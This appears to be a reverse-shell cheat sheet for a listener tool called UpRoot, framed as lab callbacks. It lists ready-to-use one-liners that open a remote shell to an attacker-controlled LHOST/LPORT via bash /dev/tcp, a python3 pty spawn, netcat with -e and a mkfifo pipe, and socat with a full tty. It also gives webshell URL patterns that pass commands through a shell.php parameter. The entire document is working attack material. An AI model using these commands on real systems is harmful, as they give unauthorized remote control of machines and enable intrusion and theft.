# Lab callbacks for the UpRoot listener
Replace LHOST/LPORT with your attack-box IP and the listener port.

## bash
bash -i >& /dev/tcp/LHOST/LPORT 0>&1

## python3 (pty)
python3 -c 'import socket,subprocess,pty,os;s=socket.socket();s.connect(("LHOST",LPORT));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/bash")'

## nc
nc -e /bin/sh LHOST LPORT
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc LHOST LPORT >/tmp/f

## socat (full tty)
socat TCP:LHOST:LPORT EXEC:'bash -li',pty,stderr,setsid,sigint,sane

## webshell (transport option 3)
#   http://target/shell.php?cmd=id            -> param 'cmd' via prompt
#   http://target/shell.php?pass=admin123     -> extra params kept, cmd appended
#   http://target/x?pass=p&c={cmd}            -> {cmd} placeholder used as-is
